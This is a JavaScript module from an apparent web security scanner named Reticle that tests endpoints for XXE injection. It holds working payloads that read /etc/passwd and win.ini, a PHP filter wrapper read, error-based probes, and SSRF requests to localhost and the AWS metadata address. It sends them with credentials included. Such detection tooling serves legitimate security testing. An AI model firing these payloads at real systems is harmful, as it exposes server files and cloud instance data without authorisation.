/**
 * Reticle - XML/XXE Injection Detection
 * Tests endpoints that accept XML input for External Entity injection.
 * Detects file disclosure, SSRF potential, and error-based XXE.
 */

const XXEInjection = (() => {
  let _running = false;
  let _aborted = false;

  // XXE payloads for different scenarios
  const FILE_READ_PAYLOADS = [
    {
      name: "Classic file read (Linux)",
      xml: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>`,
      pattern: /root:.*:0:0/,
    },
    {
      name: "Classic file read (Windows)",
      xml: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
]>
<root>&xxe;</root>`,
      pattern: /\[fonts\]/i,
    },
    {
      name: "PHP wrapper (base64)",
      xml: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
]>
<root>&xxe;</root>`,
      pattern: /[A-Za-z0-9+/]{40,}={0,2}/,
    },
    {
      name: "Parameter entity (Linux)",
      xml: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///dev/null'>">
  %eval;
]>
<root>test</root>`,
      pattern: /root:.*:0:0/,
    },
  ];

  // Error-based XXE (triggers parser errors revealing entity processing)
  const ERROR_PAYLOADS = [
    {
      name: "Invalid entity reference",
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///nonexistent_rctl_test_file">
]>
<root>&xxe;</root>`,
      patterns: [/failed to load/i, /no such file/i, /cannot open/i, /entity.*not.*found/i],
    },
    {
      name: "Recursive entity (billion laughs lite)",
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY a "AAAAAAAAAA">
  <!ENTITY b "&a;&a;&a;&a;&a;">
]>
<root>&b;</root>`,
      patterns: [/AAAAAAAAAA/, /entity.*loop/i, /entity.*recursion/i],
    },
    {
      name: "DTD syntax error probe",
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "file:///etc/passwd">
  %xxe;
]>
<root>test</root>`,
      patterns: [/DTD/i, /entity/i, /XML.*pars/i, /SAXParse/i, /libxml/i],
    },
  ];

  // SSRF detection via XXE
  const SSRF_PAYLOADS = [
    {
      name: "Internal network probe",
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://127.0.0.1:80/">
]>
<root>&xxe;</root>`,
    },
    {
      name: "Cloud metadata (AWS)",
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root>&xxe;</root>`,
      pattern: /ami-id|instance-id|hostname/i,
    },
  ];

  // Detect if an endpoint accepts XML
  const XML_CONTENT_TYPES = [
    "application/xml",
    "text/xml",
    "application/soap+xml",
    "application/xhtml+xml",
  ];

  /**
   * Test an endpoint for XXE vulnerabilities.
   * @param {string} url - Target URL
   * @param {object} options - { method, originalBody, contentType, headers }
   */
  async function testEndpoint(url, options = {}) {
    _running = true;
    _aborted = false;

    const method = options.method || "POST";
    const headers = options.headers || [];
    const contentType = options.contentType || "application/xml";

    const results = {
      url,
      method,
      vulnerable: false,
      findings: [],
      tests: [],
    };

    // Get baseline with normal XML
    const baselineXml = '<?xml version="1.0"?><root>test</root>';
    const baseResp = await sendXml(url, method, baselineXml, contentType, headers);
    if (!baseResp || _aborted) { _running = false; return results; }

    // Test file read payloads
    for (const entry of FILE_READ_PAYLOADS) {
      if (_aborted) break;

      const resp = await sendXml(url, method, entry.xml, contentType, headers);
      if (!resp) continue;

      const test = { name: entry.name, statusCode: resp.status, matched: false };

      if (entry.pattern && entry.pattern.test(resp.body)) {
        test.matched = true;
        results.vulnerable = true;
        results.findings.push({
          severity: "critical",
          category: "XML External Entity (XXE)",
          title: `XXE file disclosure: ${entry.name}`,
          description: `Successfully read server-side files via XML external entity injection.`,
          url,
          evidence: `Payload type: ${entry.name}\nPattern matched: ${entry.pattern}\nResponse excerpt: ${resp.body.substring(0, 500)}`,
          module: "injection-xxe",
        });
        results.tests.push(test);
        break; // One confirmed file read is enough
      }

      results.tests.push(test);
      await sleep(300);
    }

    // Test error-based XXE
    if (!results.vulnerable && !_aborted) {
      for (const entry of ERROR_PAYLOADS) {
        if (_aborted) break;

        const resp = await sendXml(url, method, entry.xml, contentType, headers);
        if (!resp) continue;

        const test = { name: entry.name, statusCode: resp.status, errorDetected: false };

        for (const pattern of entry.patterns) {
          if (pattern.test(resp.body) && !pattern.test(baseResp.body)) {
            test.errorDetected = true;
            results.findings.push({
              severity: "high",
              category: "XML External Entity (XXE)",
              title: `XXE error indicator: ${entry.name}`,
              description: `XML parser error messages suggest entity processing is enabled.`,
              url,
              evidence: `Payload: ${entry.name}\nError pattern: ${pattern}`,
              module: "injection-xxe",
            });
            results.vulnerable = true;
            break;
          }
        }

        results.tests.push(test);
        await sleep(300);
      }
    }

    // Test SSRF via XXE
    if (!_aborted) {
      for (const entry of SSRF_PAYLOADS) {
        if (_aborted) break;

        const resp = await sendXml(url, method, entry.xml, contentType, headers);
        if (!resp) continue;

        if (entry.pattern && entry.pattern.test(resp.body)) {
          results.vulnerable = true;
          results.findings.push({
            severity: "critical",
            category: "XML External Entity (XXE/SSRF)",
            title: `XXE-based SSRF: ${entry.name}`,
            description: `Server fetched internal resource via XXE entity, confirming SSRF capability.`,
            url,
            evidence: `Payload: ${entry.name}\nResponse contains internal data`,
            module: "injection-xxe",
          });
        }

        await sleep(300);
      }
    }

    _running = false;
    return results;
  }

  async function sendXml(url, method, xml, contentType, extraHeaders) {
    try {
      const headers = new Headers();
      headers.set("Content-Type", contentType);
      (extraHeaders || []).forEach((h) => {
        if (h.name && h.value) headers.set(h.name, h.value);
      });

      const resp = await fetch(url, {
        method,
        headers,
        body: xml,
        credentials: "include",
        signal: AbortSignal.timeout(10000),
      });
      const body = await resp.text();
      return { status: resp.status, body };
    } catch (e) {
      return null;
    }
  }

  /**
   * Check if a request looks like it accepts XML (for auto-detection).
   */
  function isXmlEndpoint(contentType) {
    if (!contentType) return false;
    return XML_CONTENT_TYPES.some((ct) => contentType.toLowerCase().includes(ct));
  }

  function isRunning() { return _running; }
  function abort() { _aborted = true; }
  function sleep(ms) { return new Promise((r) => setTimeout(r, ms)); }

  return { testEndpoint, isXmlEndpoint, isRunning, abort };
})();
